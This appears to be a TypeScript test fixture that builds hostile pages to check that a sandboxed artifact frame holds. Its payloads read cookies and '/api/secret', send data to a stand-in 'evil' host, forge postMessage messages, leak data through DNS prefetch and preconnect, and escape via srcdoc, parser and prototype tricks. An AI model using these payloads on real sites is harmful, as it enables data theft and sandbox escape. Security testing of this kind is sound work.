/**
 * The hostile artifact of studio-frame-browser.test.ts: one page that tries every way out it can without leaving itself. `evil` is the
 * attacker's address, `home` the console's. What each attempt saw ends up in `window.finished` (refused:<error> or ok:<value>).
 */
export function hostilePage(evil:string,home:string):string{
 return `<body><div id="out"></div><script>
const evil=${JSON.stringify(evil)},home=${JSON.stringify(home)},results={};
const attempt=async(name,work)=>{
 try{const value=await Promise.race([work(),new Promise(done=>setTimeout(()=>done('timeout'),1500))]);results[name]='ok:'+String(value).slice(0,80);}
 catch(error){results[name]='refused:'+error.name;}
};
const element=(tag,fields)=>Object.assign(document.createElement(tag),fields);
const add=(tag,fields)=>{const item=element(tag,fields);document.body.append(item);return item;};
const loads=(tag,fields)=>new Promise((done,fail)=>add(tag,{...fields,onload:()=>done('loaded'),onerror:()=>fail(new Error('blocked'))}));
const opens=(target,failure)=>new Promise((done,fail)=>{target.onopen=()=>done('open');target.onerror=()=>fail(new Error(failure));});
(async()=>{
 await attempt('cookie',()=>{const read=document.cookie;document.cookie='hostile=1';document.cookie='hostile=1;path=/';return read+document.cookie;});
 await attempt('localStorage',()=>localStorage.length);
 await attempt('indexedDB',()=>new Promise((done,fail)=>{const r=indexedDB.open('x');r.onsuccess=()=>done('open');r.onerror=()=>fail(r.error);}));
 await attempt('parentDocument',()=>parent.document.title);
 await attempt('topDocument',()=>top.document.title);
 await attempt('topVariable',()=>top.log.length);
 await attempt('frameElement',()=>frameElement.id);
 await attempt('fetchApi',()=>fetch(home+'/api/secret').then(r=>r.text()));
 await attempt('fetchRelative',()=>fetch('/api/secret').then(r=>r.text()));
 await attempt('fetchNoCors',()=>fetch(evil+'/no-cors',{mode:'no-cors'}));
 await attempt('xhr',()=>new Promise((done,fail)=>{const r=new XMLHttpRequest();r.open('POST',home+'/api/secret');r.withCredentials=true;r.onload=()=>done(r.responseText);r.onerror=()=>fail(new Error('blocked'));r.send('x');}));
 await attempt('websocket',()=>opens(new WebSocket(evil.replace('http','ws')+'/ws'),'blocked'));
 await attempt('eventsource',()=>opens(new EventSource(evil+'/es'),'blocked'));
 await attempt('image',()=>loads('img',{src:evil+'/image.png'}));
 await attempt('script',()=>loads('script',{src:evil+'/s.js'}));
 await attempt('stylesheet',()=>loads('link',{rel:'stylesheet',href:evil+'/s.css'}));
 await attempt('module',()=>import(evil+'/m.js'));
 await attempt('serviceWorker',()=>navigator.serviceWorker.register('/sw.js'));
 await attempt('popup',()=>{const w=open(evil+'/popup');if(!w)throw new Error('blocked');return 'opened';});
 await attempt('worker',()=>new Promise((done,fail)=>{
  const w=new Worker(URL.createObjectURL(new Blob(['fetch("'+evil+'/worker").then(()=>postMessage("reached"),()=>postMessage("refused"))'])));
  w.onmessage=event=>event.data==='refused'?fail(new Error('blocked')):done(event.data);w.onerror=()=>fail(new Error('blocked'));
 }));
 const blank=add('iframe',{});
 await attempt('blankFrame',()=>blank.contentWindow.fetch(evil+'/blank').then(r=>r.status));
 navigator.sendBeacon(evil+'/beacon','x');
 add('link',{rel:'prefetch',href:evil+'/prefetch'});add('link',{rel:'preload',as:'image',href:evil+'/preload'});
 add('video',{src:evil+'/video'});add('object',{data:evil+'/object'});add('embed',{src:evil+'/embed'});
 add('style',{textContent:'@import url('+evil+'/import.css);@font-face{font-family:e;src:url('+evil+'/font)}#out{font-family:e;background:url('+evil+'/bg)}'});
 add('iframe',{src:evil+'/nested'});add('iframe',{src:home+'/api/secret'});
 try{add('iframe',{srcdoc:'<script>fetch("'+evil+'/srcdoc").catch(()=>{});new Image().src="'+evil+'/srcdoc-image";try{top.location="'+evil+'/srcdoc-top"}catch{}<\\/script>'});}catch{}
 for(const target of ['_blank','_top','_parent']){
  const link=add('a',{href:evil+'/link'+target,target,textContent:'x'});
  link.addEventListener('click',event=>event.stopPropagation());link.click();
  const form=add('form',{action:target==='_top'?home+'/api/studio/artifacts':evil+'/form'+target,method:'post',target});
  form.append(element('input',{name:'a',value:'b'}));
  try{form.submit();}catch{}
 }
 add('a',{href:'data:text/plain,x',download:'x.txt',textContent:'x'}).click();
 try{alert('hostile');}catch{}
 const ways=[()=>{top.location=evil+'/top';},()=>{top.location.href=evil+'/top-href';},()=>{parent.location=evil+'/parent';},()=>top.location.replace(evil+'/top-replace'),()=>top.close(),()=>parent.close(),()=>history.back()];
 for(const way of ways)try{way();}catch{}
 // Forged messages, to the console directly and to the shell between them.
 const picked={selection:{text:'forged',tag:'p',selector:'p'},rect:{x:0,y:0,width:1,height:1}};
 for(const to of [parent,top]){
  to.postMessage({channel:'agentos.studio',v:1,nonce:'attacker-nonce-0000000',type:'picked',...picked},'*');
  to.postMessage({channel:'agentos.studio',v:1,nonce:'attacker-nonce-0000000',type:'init'},'*');
  to.postMessage({studio:1,t:'picked',...picked},'*');
 }
 await new Promise(done=>setTimeout(done,500));
 window.finished=results;
})();
</script>`;
}

/** One line each: a page that leaves itself to carry data out. EVIL and HOME are in scope. */
export const leavingPages:readonly (readonly [name:string,code:string])[]=[
 ['location','location=EVIL+"/self?"+document.title'],
 ['location.replace','location.replace(EVIL+"/self")'],
 ['window.open _self','open(EVIL+"/self","_self")'],
 ['meta refresh','const m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url="+EVIL+"/self";document.head.append(m)'],
 ['a link','const a=document.createElement("a");a.href=EVIL+"/self";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'],
 ['a form','const f=document.createElement("form");f.action=EVIL+"/self";document.body.append(f);f.submit()'],
 ['the console API','location=HOME+"/api/secret"'],
 ['a data: page','location="data:text/html,<script>fetch(\'"+EVIL+"/data\')<\\/script>"'],
 ['a blob: page','location=URL.createObjectURL(new Blob(["<script>new Image().src=\'"+EVIL+"/blob\'<\\/script>"],{type:"text/html"}))'],
 ['a javascript: page','location="javascript:\\"<img src="+EVIL+"/js>\\""'],
 ['a rewritten page','document.open();document.write("<img src="+EVIL+"/written><script>fetch(\'"+EVIL+"/written-fetch\')<\\/script>");document.close()'],
];
export const leavingPage=(evil:string,home:string,code:string)=>'<title>private</title><body><script>const EVIL='+JSON.stringify(evil)+',HOME='+JSON.stringify(home)+';'+code+'</script>';

/**
 * Ways to a window that still has RTCPeerConnection, from inside the artifact. RTC is code that sends a STUN packet; FRAMED the same as an
 * HTML document; `frame` a new iframe element.
 */
export const rtcWays:readonly (readonly [name:string,code:string])[]=[
 ['directly','eval0(RTC)'],
 ['srcdoc','frame.srcdoc=FRAMED;document.body.append(frame)'],
 ['setAttribute','frame.setAttribute("srcdoc",FRAMED);document.body.append(frame)'],
 ['an attribute node','const a=document.createAttribute("srcdoc");a.value=FRAMED;frame.setAttributeNode(a);document.body.append(frame)'],
 ['an attribute filled in later','const a=document.createAttribute("srcdoc");try{frame.setAttributeNode(a);}catch{}document.body.append(frame);a.value=FRAMED'],
 ['another document','const d=document.implementation.createHTMLDocument("");const f=d.createElement("iframe");f.srcdoc=FRAMED;document.body.append(f)'],
 ['another document, setAttribute','const d=document.implementation.createHTMLDocument("");const f=d.createElement("iframe");f.setAttribute("srcdoc",FRAMED);document.body.append(document.adoptNode(f))'],
 ['the document of a template','const t=document.createElement("template");const f=t.content.ownerDocument.createElement("iframe");f.srcdoc=FRAMED;document.body.append(f)'],
 ['innerHTML in another document','const d=document.implementation.createHTMLDocument("");d.body.innerHTML=TAG;document.body.append(d.body.firstChild)'],
 ['innerHTML','document.body.innerHTML=TAG'],
 ['insertAdjacentHTML','document.body.insertAdjacentHTML("beforeend",TAG)'],
 ['setHTMLUnsafe with a shadow root','const d=document.createElement("div");document.body.append(d);d.setHTMLUnsafe("<p><template shadowrootmode=closed>"+TAG+"</template></p>")'],
 ['a template','const t=document.createElement("template");t.innerHTML=TAG;document.body.append(t.content.cloneNode(true))'],
 ['document.write','document.write(TAG)'],
 ['document.write in pieces','document.write(TAG.slice(0,4));document.write(TAG.slice(4))'],
 ['document.open','document.open();document.write(TAG.slice(0,1));document.write(TAG.slice(1));document.close()'],
 ['an XML document','const d=new DOMParser().parseFromString(XML("h:iframe"),"application/xhtml+xml");document.body.append(d.documentElement)'],
 ['an XML entity','const d=new DOMParser().parseFromString("<!DOCTYPE a [<!ENTITY e \'"+XML("h:&#105;frame").replaceAll("&","&#38;").replaceAll("<","&#60;")+"\'>]><a>&e;</a>","application/xhtml+xml");document.body.append(d.documentElement.firstChild)'],
 ['XSLT','const x=new XSLTProcessor()'],
 ['changed prototypes','String.prototype.indexOf=()=>-1;String.prototype.toLowerCase=()=>"";String.prototype.slice=()=>"";String.prototype.replace=function(){return this};RegExp.prototype.exec=()=>null;Reflect.apply=()=>-1;document.body.innerHTML=TAG'],
 ['a policy of its own','const p=trustedTypes.createPolicy("mine",{createHTML:s=>s});frame.srcdoc=p.createHTML(FRAMED);document.body.append(frame)'],
 ['a second default policy','const p=trustedTypes.createPolicy("default",{createHTML:s=>s});frame.srcdoc=p.createHTML(FRAMED);document.body.append(frame)'],
 ['a blank frame','document.body.append(frame);new frame.contentWindow.RTCPeerConnection()'],
 ['a javascript: frame','frame.src="javascript:"+JSON.stringify(FRAMED);document.body.append(frame)'],
 ['a javascript: page','location="javascript:"+JSON.stringify(FRAMED)'],
 ['a javascript: link','const a=document.createElement("a");a.href="javascript:"+JSON.stringify(FRAMED);document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'],
 ['the markup itself',''],
];
export function rtcCode(stunPort:number):string{
 return `const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stunPort}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o));`;
}
export function rtcPage(stunPort:number,code:string):string{
 const rtc=rtcCode(stunPort),literal=(text:string)=>JSON.stringify(text).replaceAll('</','<\\/'),framed='<script>'+rtc+'</script>';
 return `<body><script>const RTC=${literal(rtc)},FRAMED=${literal(framed)},escaped=FRAMED.replaceAll('&','&amp;').replaceAll('<','&lt;').replaceAll('"','&quot;');
const TAG='<ifr'+'ame srcdoc="'+escaped+'"></ifr'+'ame>',XML=name=>'<'+name+' xmlns:h="http://www.w3.org/1999/xhtml" srcdoc="'+escaped+'"/>';
const eval0=code=>{const s=document.createElement('script');s.text=code;document.head.append(s);},frame=document.createElement('iframe');
window.state='ran';try{${code}}catch(error){window.state='refused:'+error.name;}</script>
${code?'':'<iframe srcdoc="'+framed.replaceAll('"','&quot;')+'"></iframe><ifr<script defer src="empty.js"></script>ame srcdoc="'+framed.replaceAll('"','&quot;')+'"></iframe>'}`;
}

/** Ways to move the tab the artifact is shown in along its history (WebKit and Firefox let a sandboxed frame do it). */
export const historyWays:readonly string[]=['history.back()','history.go(-1)','history.forward()','History.prototype.back.call(history)','Object.getPrototypeOf(history).go.call(history,-1)','navigation.back()',
 'navigation.traverseTo(navigation.entries()[0].key)','location="javascript:history.back()"','document.open();document.write("<script>history.back()<\\/script>");document.close()','document.body.innerHTML="<iframe></iframe>";frames[0].history.back()',
 'const a=document.createElement("a");a.href="javascript:history.back()";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'];
export const historyPage=(code:string)=>'<body><script>window.state="ran";setTimeout(()=>{try{'+code.replaceAll('</','<\\/')+'}catch(error){window.state="refused:"+error.name;}},200)</script>';

/**
 * Ways to make the browser look up a name or open a connection without a request, which no CSP directive covers: a name such as
 * `<data>.evil.example` carries data out by itself. URL is an address nobody else asks for, so whatever is looked up or connected to names
 * its way. `markup` is part of the page as the server got it; `code` runs in it. `alone`: the way replaces or breaks the page for others.
 * The last ones are ordinary requests the CSP refuses: the name must not be looked up for them either.
 */
export interface HintWay {name:string;markup?:string;code?:string;alone?:true;/** What the reader points at and clicks. */click?:string}
const linkTag=(rel:string,more='')=>'<link rel="'+rel+'" href="URL"'+more+'>';
const put='document.body.append(l)';
export const hintWays:readonly HintWay[]=[
 {name:'preconnect',markup:linkTag('preconnect')},
 {name:'dns-prefetch',markup:linkTag('dns-prefetch')},
 {name:'preconnect crossorigin',markup:linkTag('preconnect',' crossorigin')},
 {name:'upper case and a slash',markup:'<LINK/REL=PreConnect HREF=URL>'},
 {name:'a line break in the tag',markup:'<link\nrel=preconnect\nhref=URL>'},
 {name:'a bracket in an attribute',markup:'<link title="a>b" rel=preconnect href="URL">'},
 {name:'an opening bracket in an attribute',markup:'<link title="a<b" rel=preconnect href="URL">'},
 {name:'a very long tag',markup:'<link data-x="'+'x'.repeat(3000)+'" rel=preconnect href="URL">'},
 {name:'a tag put together by the server',markup:'<li<script defer src="empty.js"></script>nk rel=preconnect href="URL">'},
 {name:'a tag inside a tag',markup:'<li<link rel=x href=y>nk rel=preconnect href="URL">'},
 {name:'a shadow root in the markup',markup:'<div><template shadowrootmode="open">'+linkTag('preconnect')+'</template></div>'},
 {name:'inside SVG',markup:'<svg><foreignObject>'+linkTag('preconnect')+'</foreignObject></svg>'},
 ...['prefetch','prerender','preload','modulepreload','next','icon','manifest','stylesheet'].map(rel=>({name:'rel='+rel,markup:linkTag(rel,rel==='preload'?' as="image"':'')})),
 {name:'an anchor, prefetch switched on',markup:'<meta http-equiv="x-dns-prefetch-control" content="on"><a href="URL">x</a>'},
 {name:'speculation rules',markup:'<script type="speculationrules">{"prefetch":[{"source":"list","urls":["URL/s"],"eagerness":"immediate"}],"prerender":[{"source":"list","urls":["URL/p"],"eagerness":"immediate"}]}</script>'},
 {name:'an SVG image',markup:'<img src="data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22%3E%3Clink xmlns=%22http://www.w3.org/1999/xhtml%22 rel=%22preconnect%22 href=%22URL%22/%3E%3C/svg%3E">'},
 {name:'createElement',code:'const l=document.createElement("link");l.rel="preconnect";l.href="URL";'+put},
 {name:'createElement, dns-prefetch',code:'const l=document.createElement("link");l.rel="dns-prefetch";l.href="URL";'+put},
 {name:'createElement, attributes after insertion',code:'const l=document.createElement("LINK");'+put+';l.setAttribute("href","URL");l.setAttribute("rel","preconnect")'},
 {name:'createElement, a name that changes',code:'let n=0;const l=document.createElement({toString:()=>n++?"link":"p"}),m=document.createElement({toString:()=>n++?"p":"link"});for(const x of [l,m]){x.setAttribute("rel","preconnect");x.setAttribute("href","URL");document.body.append(x)}'},
 {name:'createElementNS',code:'const l=document.createElementNS("http://www.w3.org/1999/xhtml","link");l.rel="preconnect";l.href="URL";'+put},
 {name:'createElementNS with a prefix',code:'const l=document.createElementNS("http://www.w3.org/1999/xhtml","h:link");l.setAttribute("rel","preconnect");l.setAttribute("href","URL");'+put},
 {name:'another document',code:'const l=document.implementation.createHTMLDocument("").createElement("link");l.rel="preconnect";l.href="URL";'+put},
 {name:'an XHTML document',code:'const l=document.implementation.createDocument("http://www.w3.org/1999/xhtml","html").createElement("link");l.setAttribute("rel","preconnect");l.setAttribute("href","URL");'+put},
 {name:'the root of a new document',code:'const l=document.implementation.createDocument("http://www.w3.org/1999/xhtml","link").documentElement;l.setAttribute("rel","preconnect");l.setAttribute("href","URL");'+put},
 {name:'a customized element',code:'class L extends HTMLLinkElement{}customElements.define("x-hint",L,{extends:"link"});const l=new L();l.rel="preconnect";l.href="URL";'+put},
 {name:'a customized element, options that change',code:'let n=0;class L extends HTMLLinkElement{}customElements.define("x-hint-b",L,{get extends(){return n++?"link":"p"}});const l=new L();l.rel="preconnect";l.href="URL";'+put},
 {name:'innerHTML',code:'const d=document.createElement("div");document.body.append(d);d.innerHTML=TAG'},
 {name:'outerHTML',code:'const d=document.createElement("div");document.body.append(d);d.outerHTML=TAG'},
 {name:'insertAdjacentHTML',code:'document.body.insertAdjacentHTML("beforeend",TAG)'},
 {name:'createContextualFragment',code:'document.body.append(document.createRange().createContextualFragment(TAG))'},
 {name:'a template',code:'const t=document.createElement("template");t.innerHTML=TAG;document.body.append(t.content.cloneNode(true))'},
 {name:'DOMParser',code:'document.body.append(new DOMParser().parseFromString(TAG,"text/html").querySelector("link"))'},
 {name:'DOMParser, XML',code:'document.body.append(new DOMParser().parseFromString(\'<h:link xmlns:h="http://www.w3.org/1999/xhtml" rel="preconnect" href="URL"/>\',"application/xhtml+xml").documentElement)'},
 {name:'DOMParser, an XML entity',code:'document.body.append(new DOMParser().parseFromString(\'<!DOCTYPE a [<!ENTITY e "&#60;link xmlns=\\\'http://www.w3.org/1999/xhtml\\\' rel=\\\'preconnect\\\' href=\\\'URL\\\'/>">]><a>&e;</a>\',"application/xhtml+xml").documentElement.firstChild)'},
 {name:'setHTMLUnsafe',code:'const d=document.createElement("div");document.body.append(d);d.setHTMLUnsafe("<p><template shadowrootmode=closed>"+TAG+"</template></p>")'},
 {name:'setHTML',code:'const d=document.createElement("div");document.body.append(d);d.setHTML(TAG,{sanitizer:{elements:["link"],attributes:["rel","href"]}})'},
 {name:'setHTML, the default sanitizer',code:'const d=document.createElement("div");document.body.append(d);d.setHTML(TAG)'},
 {name:'Document.parseHTML',code:'document.body.append(Document.parseHTML(TAG,{sanitizer:{elements:["html","head","body","link"],attributes:["rel","href"]}}).querySelector("link"))'},
 {name:'execCommand',code:'const d=document.createElement("div");d.contentEditable="true";document.body.append(d);d.focus();document.execCommand("insertHTML",false,TAG)'},
 {name:'document.write',code:'document.write(TAG)'},
 {name:'document.write in pieces',code:'document.write(TAG.slice(0,3));document.write(TAG.slice(3,5));document.write(TAG.slice(5))'},
 {name:'an anchor by script, prefetch switched on',code:'const m=document.createElement("meta");m.httpEquiv="x-dns-prefetch-control";m.content="on";document.head.append(m);const a=document.createElement("a");a.href="URL";a.textContent="x";document.body.append(a)'},
 {name:'speculation rules by script',code:'const s=document.createElement("script");s.type="speculationrules";s.text=JSON.stringify({prefetch:[{source:"list",urls:["URL/s"],eagerness:"immediate"}]});document.head.append(s)'},
 {name:'WebTransport',code:'new WebTransport("URL/t".replace("http:","https:")).ready.catch(()=>{})'},
 {name:'fetchLater',code:'fetchLater("URL/later",{activateAfter:0})'},
 {name:'a payment method',code:'new PaymentRequest([{supportedMethods:"URL/pay".replace("http:","https:")}],{total:{label:"x",amount:{currency:"USD",value:"1"}}}).canMakePayment().catch(()=>{})'},
 {name:'attribution',code:'const i=document.createElement("img");i.setAttribute("attributionsrc","URL/a");i.src="data:,";document.body.append(i)'},
 {name:'a policy report',code:'const m=document.createElement("meta");m.httpEquiv="Content-Security-Policy";m.content="img-src data:; report-uri URL/r";document.head.append(m);new Image().src="http://127.0.0.1:9/x"'},
 {name:'document.open',alone:true,code:'document.open();document.write(TAG);document.close()'},
 {name:'document.open in pieces',alone:true,code:'document.open();document.write(TAG.slice(0,1));document.write(TAG.slice(1));document.close()'},
 {name:'changed prototypes',alone:true,code:'String.prototype.indexOf=()=>-1;String.prototype.toLowerCase=()=>"";String.prototype.slice=()=>"";String.prototype.startsWith=String.prototype.endsWith=()=>false;RegExp.prototype.test=()=>false;Reflect.apply=()=>-1;Array.prototype.includes=()=>false;const l=document.createElement("link");l.rel="preconnect";l.href="URL";'+put+';document.body.insertAdjacentHTML("beforeend",TAG)'},
 {name:'document.open, an anchor',alone:true,code:'document.open();document.write(\'<meta http-equiv="x-dns-prefetch-control" content="on"><a href="URL">x</a>\');document.close()'},
 {name:'the element\'s own method',alone:true,code:'delete Document.prototype.createElement;delete document.createElement;const l=HTMLDocument.prototype.createElement.call(document,"link");l.rel="preconnect";l.href="URL";'+put},
 {name:'a link the reader clicks',markup:'<p><a id="pointed" href="URL">pointed</a></p>',click:'#pointed'},
 {name:'a link in a closed shadow root the reader clicks',alone:true,code:'const d=document.createElement("div");d.id="closed";document.body.append(d);d.attachShadow({mode:"closed"}).innerHTML=\'<a href="URL" style="display:block;height:40px">x</a>\'',click:'#closed'},
 {name:'styles',markup:'<style>@import url("URL/i.css");@font-face{font-family:e;src:url("URL/f")}body{font-family:e;background:url("URL/b")}</style>'},
 {name:'an image',markup:'<img src="URL/i" srcset="URL/s 2x">'},
 {name:'a frame',markup:'<iframe src="URL/f"></iframe><object data="URL/o"></object><embed src="URL/e">'},
 {name:'media',markup:'<video src="URL/v" poster="URL/p"></video>'},
 {name:'a script',markup:'<script src="URL/s.js"></script>'},
 {name:'fetch',code:'fetch("URL/f",{mode:"no-cors"}).catch(()=>{})'},
 {name:'a WebSocket',code:'new WebSocket("URL/w".replace("http","ws"))'},
 {name:'a beacon',code:'navigator.sendBeacon("URL/b","x")'},
 {name:'a popup',code:'open("URL/popup")'},
 {name:'an event source',code:'new EventSource("URL/es")'},
 {name:'a worker',code:'new Worker(URL.createObjectURL(new Blob([\'fetch("URL/worker").catch(()=>{})\'])))'},
 {name:'a module',code:'const s=document.createElement("script");s.type="module";s.text=\'import("URL/m.js").catch(()=>{})\';document.head.append(s)'},
 {name:'a prefetch by script',code:'const l=document.createElement("link");l.rel="prefetch";l.href="URL/p";'+put},
 {name:'a preload by script',code:'const l=document.createElement("link");l.rel="preload";l.as="image";l.href="URL/p";'+put},
 // Clicks a script makes on a link that opens a window (WebKit connects before the sandbox refuses it), past every listener of the frame.
 ...([
  ['stopped at the link','document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'],
  ['stopped by a passive listener','document.body.append(a);a.addEventListener("click",e=>e.stopImmediatePropagation(),{passive:true});a.click()'],
  ['stopped with cancelBubble','document.body.append(a);a.onclick=e=>{e.cancelBubble=true};a.click()'],
  ['stopped at the window','document.body.append(a);const f=e=>e.stopImmediatePropagation();addEventListener("click",f,true);a.click();removeEventListener("click",f,true)'],
  ['of an element in no document','a.click()'],
  ['inside an element in no document','const b=document.createElement("b");a.append(b);b.click()'],
  ['as an event in no document','a.dispatchEvent(new MouseEvent("click",{bubbles:true,cancelable:true,composed:true}))'],
  ['as an event that cannot be cancelled','document.body.append(a);a.dispatchEvent(new MouseEvent("click",{bubbles:true}))'],
  ['as an event that does not bubble','document.body.append(a);a.dispatchEvent(new MouseEvent("click",{cancelable:true}))'],
  ['as an event stopped beforehand','document.body.append(a);const e=new MouseEvent("click",{bubbles:true,cancelable:true});e.stopPropagation();a.dispatchEvent(e)'],
  ['as a plain event on its text','document.body.append(a);a.firstChild.dispatchEvent(new Event("click",{bubbles:true}))'],
  ['with the address set on the way','a.removeAttribute("href");document.body.append(a);a.addEventListener("click",e=>{a.href="URL/late";e.stopPropagation()});a.click()'],
  ['in a closed shadow root','const d=document.createElement("div");document.body.append(d);d.attachShadow({mode:"closed"}).append(a);const f=e=>e.stopImmediatePropagation();d.addEventListener("click",f,true);a.click()'],
  ['in a closed shadow root, not composed','const d=document.createElement("div");document.body.append(d);d.attachShadow({mode:"closed"}).append(a);a.dispatchEvent(new MouseEvent("click",{bubbles:true,cancelable:true}))'],
  ['around a slot','const d=document.createElement("div"),b=document.createElement("b");d.append(b);const r=d.attachShadow({mode:"closed"});a.append(document.createElement("slot"));r.append(a);b.dispatchEvent(new MouseEvent("click",{bubbles:true,cancelable:true,composed:true}))'],
  ['in SVG','const g=document.createElementNS("http://www.w3.org/2000/svg","svg"),l=document.createElementNS("http://www.w3.org/2000/svg","a");l.setAttribute("href","URL/svg");l.setAttribute("target","_blank");g.append(l);document.body.append(g);l.addEventListener("click",e=>e.stopPropagation());l.dispatchEvent(new MouseEvent("click",{bubbles:true,cancelable:true}))'],
 ] as const).map(([name,code])=>({name:'a click '+name,code:'const a=document.createElement("a");a.href="URL/window";a.target="_blank";a.textContent="x";'+code})),
 {name:'a click after document.open',alone:true,code:'const click=()=>{const a=document.createElement("a");a.href="URL/window";a.target="_blank";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()};document.open();document.write("<p>");click();document.close();click()'},
 {name:'a click while document.write replaces the page',alone:true,code:'setTimeout(()=>{const s=document.createElement("script");s.text=\'document.write("<script>const a=document.createElement(\\\\"a\\\\");a.href=\\\\"URL/window\\\\";a.target=\\\\"_blank\\\\";document.documentElement.append(a);a.click()<\\\\/script>")\';document.body.append(s)},100)'},
 {name:'a link the reader clicks after document.write replaced the page',alone:true,code:'setTimeout(()=>{document.write(\'<a id="late" href="URL" target="_blank" style="display:block;height:40px">x</a>\');document.close();addEventListener("mousedown",e=>e.stopImmediatePropagation(),true);addEventListener("click",e=>e.stopImmediatePropagation(),true)},100)',click:'#late'},
 {name:'a link in a closed shadow root of the markup the reader clicks',alone:true,markup:'<div id="rooted"><template shadowrootmode="&#99;losed"><a href="URL" target="_blank" style="display:block;height:40px">x</a></template></div>',click:'#rooted'},
 ...['_blank','_top','_parent'].flatMap(target=>[
  {name:'a link to '+target,alone:true as const,code:'const a=document.createElement("a");a.href="URL/link";a.target="'+target+'";a.textContent="x";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'},
  {name:'a form to '+target,alone:true as const,code:'const f=document.createElement("form");f.action="URL/form";f.method="post";f.target="'+target+'";document.body.append(f);f.submit()'},
 ]),
 {name:'the tab',alone:true,code:'top.location="URL/top"'},
 {name:'the tab, replaced',alone:true,code:'top.location.replace("URL/top")'},
 {name:'the parent',alone:true,code:'parent.location="URL/parent"'},
 {name:'a form',alone:true,code:'const f=document.createElement("form");f.action="URL/form";document.body.append(f);f.submit()'},
 {name:'the page itself',alone:true,code:'location="URL/self"'},
 {name:'a refresh',alone:true,markup:'<meta http-equiv="refresh" content="0;url=URL/refresh">'},
];
/** One page with these ways, each with an address of its own. What became of the ones that run is in window.states, by name. */
export function hintPage(ways:readonly {way:HintWay;url:string}[]):string{
 // The markup ways are the only tags the server sees: '<' in a script's strings is escaped, or the server's rewriting would hide the guard's part.
 const script=(text:string)=>'<script>'+text.replaceAll('<','\\u003c')+'</script>';
 return '<body><script>window.states={}</script>'+ways.map(({way,url})=>{
  const name=JSON.stringify(way.name),fill=(text:string)=>text.replace(/\bURL\b(?!\.)/g,url);
  return fill(way.markup??'')+(way.code===undefined?'':script('try{(()=>{const TAG='+JSON.stringify(fill(linkTag('preconnect')))+';states['+name+']="ran";'+fill(way.code)+'})();}catch(error){states['+name+']="refused:"+error.name}'));
 }).join('\n')+'<script>window.hinted=true</script>';
}
